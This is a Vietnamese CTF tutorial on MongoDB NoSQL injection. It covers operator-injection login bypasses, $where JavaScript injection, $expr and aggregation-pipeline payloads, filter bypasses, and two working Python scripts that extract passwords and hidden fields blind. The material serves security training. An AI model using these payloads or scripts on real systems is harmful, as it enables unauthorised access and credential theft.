# NoSQL Injection

NoSQL injection là họ hàng của SQL injection, nhưng xảy ra với các cơ sở dữ liệu không dùng SQL, phổ biến nhất là **MongoDB**. Trong CTF, gần như mọi bài NoSQL injection đều là MongoDB đứng sau một ứng dụng Node.js (Express) hoặc PHP.

Điểm khác biệt lớn nhất: với MongoDB, câu truy vấn là một **đối tượng** (object), không phải một chuỗi. Vì vậy cách tấn công phổ biến nhất không phải là "đóng dấu nháy" mà là **gửi một đối tượng thay cho một chuỗi**.

![Operator injection trong MongoDB](hinh-anh/operator-injection.svg)

> **Môi trường đã chạy thử:** MongoDB 8.3, thư viện `mongodb` 7.10 và Mongoose 9.13 cho Node.js, Express 4.22 và 5.3. Mọi payload trong trang đều đã chạy, kể cả hai script dò dữ liệu. Mục [Lấy flag](#lấy-flag) chạy trên một lab cất flag thật ở mật khẩu admin, trường ẩn, bản ghi ẩn và collection khác.

## Mục lục

- [Hiểu nhanh lỗ hổng](#hiểu-nhanh-lỗ-hổng)
- [Dấu hiệu nhận biết](#dấu-hiệu-nhận-biết)
- [Phát hiện nhanh](#phát-hiện-nhanh)
- [Gửi đối tượng qua form và query string](#gửi-đối-tượng-qua-form-và-query-string)
- [Vượt trang đăng nhập](#vượt-trang-đăng-nhập)
- [Lấy dữ liệu bằng $regex](#lấy-dữ-liệu-bằng-regex)
- [Injection JavaScript trong $where](#injection-javascript-trong-where)
- [Tìm tên trường bị ẩn](#tìm-tên-trường-bị-ẩn)
- [Khi JavaScript bị tắt: dùng $expr](#khi-javascript-bị-tắt-dùng-expr)
- [Khi bạn điều khiển cả aggregation pipeline](#khi-bạn-điều-khiển-cả-aggregation-pipeline)
- [Vượt bộ lọc](#vượt-bộ-lọc)
- [Khi không thấy kết quả](#khi-không-thấy-kết-quả)
- [Lấy flag](#lấy-flag)
- [Script dò dữ liệu](#script-dò-dữ-liệu)
- [Các cơ sở dữ liệu NoSQL khác](#các-cơ-sở-dữ-liệu-nosql-khác)
- [Luyện tập](#luyện-tập)
- [Tham khảo](#tham-khảo)

## Hiểu nhanh lỗ hổng

Một trang đăng nhập viết bằng Node.js thường trông như sau:

```js
const user = await db.collection('users').findOne({
  username: req.body.username,
  password: req.body.password
});
```

Lập trình viên nghĩ `req.body.password` luôn là một chuỗi. Nhưng nếu bạn gửi body JSON thế này:

```json
{"username": "admin", "password": {"$ne": null}}
```

thì câu truy vấn trở thành "tìm người dùng tên admin có mật khẩu **khác null**". Mật khẩu nào cũng khác null, nên bạn vào được tài khoản admin. Đây gọi là **operator injection**: bạn chèn một toán tử của MongoDB (`$ne`, `$gt`, `$regex`...) vào chỗ lẽ ra chỉ có giá trị.

Dạng thứ hai hiếm hơn nhưng nguy hiểm hơn: **JavaScript injection**. MongoDB cho phép viết điều kiện bằng JavaScript qua toán tử `$where`. Nếu ứng dụng ghép chuỗi bạn gửi vào đoạn JavaScript đó, bạn có thể đóng dấu nháy và viết logic tuỳ ý, giống hệt SQL injection.

## Dấu hiệu nhận biết

- Ứng dụng Node.js: header `X-Powered-By: Express`, API nhận và trả JSON.
- ID có dạng 24 ký tự hex như `65a1f0c2e4b0a1b2c3d4e5f6`. Đó là `ObjectId` của MongoDB.
- Thông báo lỗi chứa `MongoServerError`, `CastError` (của Mongoose), `JSInterpreterFailure`, `$where`, hoặc `SyntaxError: '' literal not terminated`.
- Bài có tính năng đăng nhập, tìm kiếm, lọc theo danh mục, tra cứu người dùng.

## Phát hiện nhanh

| Payload | Gửi ở đâu | Nếu có lỗi, bạn sẽ thấy |
|---|---|---|
| `{"password": {"$ne": null}}` | Body JSON | Đăng nhập thành công, hoặc kết quả khác hẳn |
| `password[$ne]=x` | Form hoặc query string | Như trên (xem mục dưới để biết khi nào cách này chạy) |
| `{"username": {"$regex": ".*"}}` | Body JSON | Ra mọi bản ghi |
| `'` | Chuỗi bị ghép vào `$where` | Lỗi `SyntaxError` của JavaScript |
| `Gifts'\|\|1\|\|'` | Chuỗi bị ghép vào `$where` | Ra nhiều kết quả hơn bình thường, kể cả mục bị ẩn |
| `Gifts' && 0 && 'x` và `Gifts' && 1 && 'x` | Chuỗi bị ghép vào `$where` | Cặp đầu rỗng, cặp sau bình thường |

Mẹo quan trọng: **form gửi dạng urlencoded thì vẫn thử đổi sang JSON**. Sửa header thành `Content-Type: application/json` và viết lại body thành JSON. Rất nhiều server Express bật sẵn bộ đọc JSON dù giao diện chỉ dùng form.

## Gửi đối tượng qua form và query string

Không phải lúc nào bạn cũng gửi được JSON. Khi đó, cú pháp ngoặc vuông giúp tạo đối tượng từ form hay query string, **nhưng chỉ khi server dùng bộ đọc hiểu cú pháp này**. Kết quả kiểm thử với `password[$ne]=x`:

| Server | Query string | Form urlencoded | Body JSON |
|---|---|---|---|
| Express 4 (mặc định) | `{"password":{"$ne":"x"}}` | `{"password":{"$ne":"x"}}` | Được |
| Express 5 (mặc định) | `{"password[$ne]":"x"}`, chỉ là chuỗi | `{"password[$ne]":"x"}`, chỉ là chuỗi | Được |
| PHP 8.3 | `$_GET['password']` là mảng `['$ne' => 'x']` | Tương tự với `$_POST` | Chỉ khi code tự gọi `json_decode` |

Express 5 đã đổi mặc định để an toàn hơn. Gặp Express 5 thì hãy chuyển sang body JSON.

Ở bài PHP, mảng này thường được đưa thẳng vào thư viện MongoDB của PHP, và `['$ne' => 'x']` được hiểu y như `{"$ne": "x"}`.

## Vượt trang đăng nhập

```json
{"username": "admin", "password": {"$ne": null}}
{"username": "admin", "password": {"$gt": ""}}
{"username": {"$regex": "^adm"}, "password": {"$ne": ""}}
{"username": {"$in": ["admin", "administrator", "root"]}, "password": {"$gt": ""}}
{"username": {"$nin": ["admin"]}, "password": {"$ne": ""}}
```

Mỗi dòng có lý do riêng:

- `$ne` (khác) và `$gt` (lớn hơn chuỗi rỗng) đều đúng với mọi mật khẩu.
- `$regex` dùng khi bạn **không biết chính xác** tên admin, ví dụ tên có thêm hậu tố ngẫu nhiên như `admin8f2k`.
- `$in` thử nhiều tên cùng lúc trong một request.
- `$nin` (không nằm trong) cho bạn đăng nhập thành **người khác** admin. Hữu ích khi flag nằm ở một tài khoản thường.

Dạng form (Express 4, PHP):

```text
username=admin&password[$ne]=x
username[$regex]=^adm&password[$ne]=x
```

Khi trang đăng nhập dùng `$where` ghép chuỗi (`this.username == '...' && this.password == '...'`):

```text
Tên đăng nhập: admin' || '1'=='1        mật khẩu: gì cũng được
Mật khẩu:      ' || 'a'=='a             (đăng nhập thành người đầu tiên)
```

## Lấy dữ liệu bằng $regex

Đăng nhập được thôi chưa đủ, flag thường **chính là mật khẩu** của admin. Bạn đoán từng phần mật khẩu bằng `$regex`, và trang trả lời có hay không qua việc đăng nhập thành công hay thất bại:

```json
{"username": "admin", "password": {"$regex": "^.{14}$"}}
{"username": "admin", "password": {"$regex": "^F"}}
{"username": "admin", "password": {"$regex": "^FLAG\\{"}}
{"username": "admin", "password": {"$regex": "^FLAG\\{[a-m]"}}
```

- Dòng đầu: mật khẩu có đúng 14 ký tự không? Thay số để tìm độ dài.
- Dòng thứ hai và thứ ba: mật khẩu có bắt đầu bằng `F`, bằng `FLAG{` không?
- Dòng cuối: ký tự tiếp theo có nằm trong khoảng `a` đến `m` không? Chia đôi tập ký tự như vậy giúp bạn tìm mỗi ký tự trong khoảng 7 request thay vì thử lần lượt cả bảng chữ cái.

Ba điều cần nhớ khi viết regex:

- **Escape ký tự đặc biệt** của regex: `. * + ? ( ) [ ] { } | \ ^ $`. Dấu `.` khớp với mọi ký tự, nên `^FLAG.n` khớp cả `FLAG{n`. Trong JSON, mỗi dấu `\` phải viết thành `\\`.
- Regex mặc định **phân biệt hoa thường**. Thêm `"$options": "i"` nếu muốn bỏ qua.
- Luôn có `^` ở đầu, nếu không regex sẽ khớp ở bất kỳ vị trí nào trong chuỗi.

Làm bằng tay rất lâu, hãy dùng [script ở cuối trang](#script-dò-dữ-liệu).

## Injection JavaScript trong $where

Khi ứng dụng ghép chuỗi vào `$where`, ví dụ:

```js
db.products.find({ $where: "this.category == '" + category + "' && this.released == 1" })
```

thì bạn đang viết JavaScript chạy trên máy chủ cơ sở dữ liệu. Các payload đã chạy thử:

| Mục đích | Payload |
|---|---|
| Phát hiện | `'` gây lỗi `SyntaxError` |
| Hiện mọi bản ghi, kể cả bị ẩn | `Gifts'\|\|1\|\|'` |
| Cặp đúng/sai | `Gifts' && 1 && 'x` và `Gifts' && 0 && 'x` |
| Hỏi về ký tự đầu của mật khẩu | `admin' && this.password[0]=='F' \|\| 'a'=='b` |
| Hỏi độ dài | `admin' && this.password.length==14 \|\| 'a'=='b` |
| Dùng regex | `admin' && this.password.match(/^FLAG\{/) \|\| 'a'=='b` |
| Cắt bỏ phần còn lại | `admin'%00` (byte null; trong body JSON thì viết `admin'\u0000`) |

Vì sao có đuôi `|| 'a'=='b`? Đoạn mã gốc còn một dấu nháy đóng ở cuối (`'`), bạn cần một chuỗi để "đỡ" dấu nháy đó cho cú pháp hợp lệ. `'a'=='b` luôn sai, nên nó không làm thay đổi kết quả.

**Comment `//` không dùng được ở đây.** MongoDB bọc đoạn mã của bạn trong một hàm trên cùng một dòng, nên `//` cắt luôn dấu `}` đóng hàm và gây lỗi `missing } after function body`. Thay vào đó, dùng byte null `%00` (MongoDB bỏ qua mọi thứ sau nó) hoặc tự cân bằng dấu nháy như các payload ở trên.

MongoDB cũng có hàm `sleep()` trong `$where`, nhưng nó chạy cho **từng bản ghi** nên rất dễ làm treo server. Hầu như lúc nào bạn cũng dùng được kiểu đúng/sai ở trên, nên repo không đưa kiểu dò bằng thời gian vào.

## Tìm tên trường bị ẩn

Nếu server **gộp nguyên body JSON** vào câu truy vấn, bạn chèn thêm được một toán tử `$where` đứng ngang hàng với các trường khác:

```json
{"username": "admin", "password": {"$ne": "x"}, "$where": "Object.keys(this)[1].match('^.{0}u.*')"}
```

`Object.keys(this)` là danh sách tên các trường của bản ghi, ví dụ `["_id", "username", "password", "role"]`. Payload trên hỏi: "tên trường thứ 2 có ký tự ở vị trí 0 là `u` không?". Tăng số trong `.{0}` để đi tới ký tự tiếp theo, tăng chỉ số `[1]` để chuyển sang trường khác.

Cách này rất hữu ích khi flag hay token đặt lại mật khẩu nằm ở một trường có tên lạ mà bạn không biết. Tìm được tên trường rồi thì đọc giá trị của nó:

```json
{"username": "admin", "password": {"$ne": "x"}, "$where": "this.resetToken.match('^a')"}
```

## Khi JavaScript bị tắt: dùng $expr

Máy chủ có thể tắt JavaScript (`$where` báo lỗi). Khi đó `$expr` vẫn cho bạn hỏi đúng/sai về dữ liệu mà không cần JavaScript:

```json
{"username": "admin", "password": {"$ne": "x"}, "$expr": {"$eq": [{"$substrCP": ["$password", 0, 1]}, "F"]}}
{"username": "admin", "password": {"$ne": "x"}, "$expr": {"$eq": [{"$strLenCP": "$password"}, 14]}}
{"username": "admin", "password": {"$ne": "x"}, "$expr": {"$regexMatch": {"input": "$password", "regex": "^FLAG"}}}
```

`$password` (có dấu `$` đứng trước) là giá trị của trường `password` trong bản ghi.

## Khi bạn điều khiển cả aggregation pipeline

Một số tính năng thống kê, tìm kiếm nâng cao nhận nguyên một "pipeline" từ người dùng rồi đưa vào `aggregate()`. Khi đó bạn dùng `$lookup` để đọc **một collection khác**:

```json
[{"$limit": 1}, {"$lookup": {"from": "users", "pipeline": [], "as": "u"}}]
```

Kết quả trả về có thêm mảng `u` chứa toàn bộ collection `users`, kể cả mật khẩu.

## Vượt bộ lọc

| Bộ lọc | Cách vượt | Ghi chú |
|---|---|---|
| Chặn chuỗi `$ne` trong body | `{"$ne": null}` | JSON cho phép viết ký tự dưới dạng `$`. Bộ lọc đọc dữ liệu thô không thấy `$ne`, nhưng sau khi giải mã JSON thì vẫn là `$ne` |
| Chặn riêng `$ne` | `$gt`, `$nin`, `$regex`, `$in`, `$exists`, `{"$not": {"$eq": "x"}}` | Có rất nhiều toán tử cho cùng một ý "khác giá trị này" |
| Chỉ kiểm tra form | Đổi sang body JSON | Sửa `Content-Type` thành `application/json` |
| Kiểm tra `typeof password === 'string'` | Không vượt được operator injection | Chuyển sang tìm chỗ ghép chuỗi vào `$where` |
| Mongoose với `sanitizeFilter` | Không vượt được operator injection | Lỗi `Cast to string failed` là dấu hiệu bộ lọc này đang bật |

Cách vượt `$ne` đã được kiểm thử trên một ứng dụng Express chặn chữ `$ne` trong body thô. Các dòng `$gt`, `$nin`, `$not` cũng đều đăng nhập được.

## Khi không thấy kết quả

- Server là Express 5 hay một framework không đọc ngoặc vuông? Chuyển sang body JSON.
- Server không đọc JSON? Thử cú pháp ngoặc vuông trong form, trong query string.
- Lỗi `CastError` hay `Cast to string failed`: Mongoose đang ép kiểu hoặc bật `sanitizeFilter`. Operator injection khó thành công, hãy tìm chỗ khác.
- Đăng nhập dùng `bcrypt` để so mật khẩu? Khi đó server tìm người dùng theo tên trước rồi mới so mật khẩu bằng mã, nên operator injection ở trường `password` không ăn thua. Nhưng nếu thông báo lỗi khác nhau giữa "không có người dùng" và "sai mật khẩu", bạn vẫn dò được tên người dùng bằng `$regex` ở trường `username`.
- Thử cả các tham số khác: tham số tìm kiếm, bộ lọc, sắp xếp, phân trang.

## Lấy flag

Đăng nhập được bằng `{"$ne": null}` mới chỉ là vượt cửa. Flag thường nằm sâu hơn một chút: trong mật khẩu, trong một trường có tên lạ, trong bản ghi bị ẩn, hay ở một collection khác. Mọi payload dưới đây đã chạy trên Express 4.22, thư viện `mongodb` 7.10 và MongoDB 8.3, với flag thật cất ở đủ bốn chỗ đó.

| Flag nằm ở | Bạn đang có | Payload | Kết quả thử |
|---|---|---|---|
| Mật khẩu của admin | Form đăng nhập nhận đối tượng | `{"username": "admin", "password": {"$regex": "^FLAG\\{"}}` | Đăng nhập thành công nghĩa là mật khẩu bắt đầu bằng `FLAG{`. Đọc trọn bằng [script $regex](#script-dò-dữ-liệu) |
| Bản ghi bị ẩn | Tham số ghép chuỗi vào `$where` | `Gifts'\|\|1\|\|'` | Trả về cả sản phẩm ẩn, flag nằm trong mô tả của nó |
| Bản ghi bị ẩn, chỉ lấy đúng nó | Như trên | `x'\|\|this.released==0\|\|'` | Chỉ trả về sản phẩm ẩn |
| Collection khác | Pipeline của `aggregate()` | `[{"$unionWith": "secrets"}]` | Nối nguyên collection `secrets` vào kết quả |
| Collection khác, gắn vào từng bản ghi | Như trên | `[{"$limit": 1}, {"$lookup": {"from": "secrets", "pipeline": [], "as": "s"}}]` | Bản ghi đầu tiên có thêm mảng `s` chứa toàn bộ `secrets` |
| Trường có tên lạ | Body JSON được gộp nguyên vào truy vấn | Script bên dưới | Đọc ra tên mọi trường, rồi giá trị trường ẩn |

Hai lưu ý từ lúc thử:

- **Pipeline không liệt kê được collection.** Stage `$listClusterCatalog` báo lỗi `must run on a database, not a collection` khi chạy qua `collection.aggregate()`. Hãy đoán các tên quen: `flag`, `flags`, `secret`, `secrets`, `admin`, `config`, `users`.
- **Ký tự `{` trong `$regex` nên escape**: viết `\\{` trong JSON (tức `\{` trong regex), vì `{` là ký tự đặc biệt của regex. Script `$regex` ở cuối trang tự làm việc này bằng `re.escape`.

### Đọc trường có tên lạ bằng $where

Khi server gộp nguyên body JSON vào truy vấn, bạn thêm được `$where` để hỏi MongoDB bất kỳ câu đúng/sai nào bằng JavaScript. Script dưới đây hỏi theo hai bước: đầu tiên đọc `Object.keys(this).join(',')` (danh sách tên trường của bản ghi admin), sau đó đọc giá trị của trường bạn chọn. Mỗi ký tự tốn khoảng 7 request:

```python
import sys
import time
import requests

URL = sys.argv[1] if len(sys.argv) > 1 else "http://target/login"
s = requests.Session()


def dung(bieu_thuc):
    """Hỏi MongoDB một câu đúng/sai bằng JavaScript trong $where."""
    body = {"username": "admin", "$where": bieu_thuc}
    r = s.post(URL, json=body, timeout=10)
    time.sleep(0.2)                              # giữ nhịp vừa phải
    return r.status_code == 200                  # đăng nhập thành công = đúng


def lay(bieu_thuc, toi_da=300):
    """Đọc giá trị chuỗi của một biểu thức JavaScript, từng ký tự một."""
    ket_qua = ""
    for i in range(toi_da):
        thap, cao = 0, 127
        while thap < cao:
            giua = (thap + cao) // 2
            if dung(f"String({bieu_thuc}).charCodeAt({i}) > {giua}"):
                thap = giua + 1
            else:
                cao = giua
        if thap == 0:                            # hết chuỗi: charCodeAt trả về NaN
            break
        ket_qua += chr(thap)
        print("\r" + ket_qua, end="", flush=True)
    print()
    return ket_qua


print("Các trường:", lay("Object.keys(this).join(',')"))
truong = input("Đọc trường nào: ").strip()
print("Giá trị:", lay("this." + truong))
```

Chạy: `python nosql_do.py http://target/login`. Kết quả thử, hết khoảng 1 phút 25 giây cho cả hai bước:

```text
Các trường: _id,username,password,bi_mat_9a
Đọc trường nào: bi_mat_9a
Giá trị: FLAG{p2h_mongo_truong_an}
```

So với cách dò từng tên trường bằng `match()` ở mục [Tìm tên trường bị ẩn](#tìm-tên-trường-bị-ẩn), cách này đọc cả danh sách trong một lượt và so sánh bằng mã ký tự nên không vướng ký tự đặc biệt của regex. Nếu server tắt JavaScript (`$where` báo lỗi), chuyển sang [$expr](#khi-javascript-bị-tắt-dùng-expr).

Flag nằm ở tài khoản khác admin? Đăng nhập lần lượt từng người bằng `{"username": {"$nin": ["admin"]}, "password": {"$ne": null}}`. Mỗi lần server chào một người mới, thêm tên người đó vào danh sách `$nin` rồi gửi lại (đã thử: lần lượt ra `guest` rồi `admin` khi đổi danh sách).

## Script dò dữ liệu

Script dưới đây đọc mật khẩu của `admin` bằng `$regex`, chia đôi tập ký tự để mỗi ký tự chỉ tốn khoảng 7 đến 9 request. Đã chạy thử, đọc đúng một mật khẩu 14 ký tự sau khoảng 120 request. Cài thư viện bằng `pip install requests`, sửa `URL` và cách nhận biết đăng nhập thành công cho đúng bài:

```python
import re, string, sys, time
import requests

URL = sys.argv[1] if len(sys.argv) > 1 else "http://localhost:3000/login"
USER = "admin"
CHARS = string.ascii_letters + string.digits + "_{}-!@#$.?"

def thu(mau):
    """Gửi một request. Trả về True nếu đăng nhập thành công."""
    body = {"username": USER, "password": {"$regex": mau}}
    r = requests.post(URL, json=body, timeout=10)
    time.sleep(0.2)                      # đi chậm để không làm phiền server
    return r.status_code == 200

def lop(ds):
    """Biến danh sách ký tự thành lớp ký tự regex, ví dụ abc -> [abc]."""
    return "[" + "".join("\\" + c if c in "\\]^-[" else c for c in ds) + "]"

da_biet = ""
while not thu("^" + re.escape(da_biet) + "$"):
    ung_vien = CHARS
    while len(ung_vien) > 1:             # chia đôi tập ký tự cho tới khi còn một
        nua = ung_vien[:len(ung_vien) // 2]
        ung_vien = nua if thu("^" + re.escape(da_biet) + lop(nua)) else ung_vien[len(nua):]
    if not thu("^" + re.escape(da_biet + ung_vien)):
        print("Gặp ký tự không có trong CHARS, hãy bổ sung rồi chạy lại.")
        break
    da_biet += ung_vien
    print(da_biet)
print("Kết quả:", da_biet)
```

Cách script hoạt động:

1. Kiểm tra `^đã_biết$`: nếu khớp thì đã đọc xong toàn bộ.
2. Nếu chưa, chia `CHARS` làm đôi và hỏi "ký tự tiếp theo có nằm trong nửa đầu không?". Lặp lại cho tới khi chỉ còn một ký tự.
3. Kiểm tra lại ký tự vừa tìm được. Nếu sai nghĩa là ký tự thật không có trong `CHARS`, script dừng và nhắc bạn bổ sung.

Với form urlencoded (Express 4, PHP), đổi dòng `body` và `requests.post` thành:

```python
r = requests.post(URL, data={"username": USER, "password[$regex]": mau}, timeout=10)
```

## Các cơ sở dữ liệu NoSQL khác

Ít gặp hơn nhiều trong CTF, ghi lại để bạn nhận ra khi gặp:

| Cơ sở dữ liệu | Điểm đáng chú ý |
|---|---|
| CouchDB | API HTTP. Thử `/_all_dbs`, `/<db>/_all_docs?include_docs=true`. Truy vấn kiểu Mango cũng dùng toán tử như `{"$gt": null}` |
| Redis | Thường bị khai thác qua SSRF (giao thức `gopher://`), xem [SSRF](../SSRF/README.md) |
| Elasticsearch | Truy vấn `query_string` cho phép cú pháp như `*`, `OR`, `field:value` để đọc dữ liệu ngoài phạm vi |
| Cassandra (CQL) | Cú pháp gần giống SQL, các ý tưởng của [SQL Injection](../SQL-Injection/README.md) áp dụng được phần lớn |

## Luyện tập

- [PortSwigger Web Security Academy: NoSQL injection](https://portswigger.net/web-security/nosql-injection) (4 lab: phát hiện, vượt đăng nhập, lấy dữ liệu, tìm trường bị ẩn).
- picoCTF: bài "No Sql Injection" trong picoGym.
- Root-Me: "NoSQL injection - Authentication" và "NoSQL injection - Blind".

## Tham khảo

- [PayloadsAllTheThings: NoSQL Injection](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/NoSQL%20Injection)
- [PortSwigger: NoSQL injection](https://portswigger.net/web-security/nosql-injection)
- [HackTricks: NoSQL injection](https://hacktricks.wiki/en/pentesting-web/nosql-injection.html)
- [Tài liệu MongoDB: các toán tử truy vấn](https://www.mongodb.com/docs/manual/reference/mql/query-predicates/)
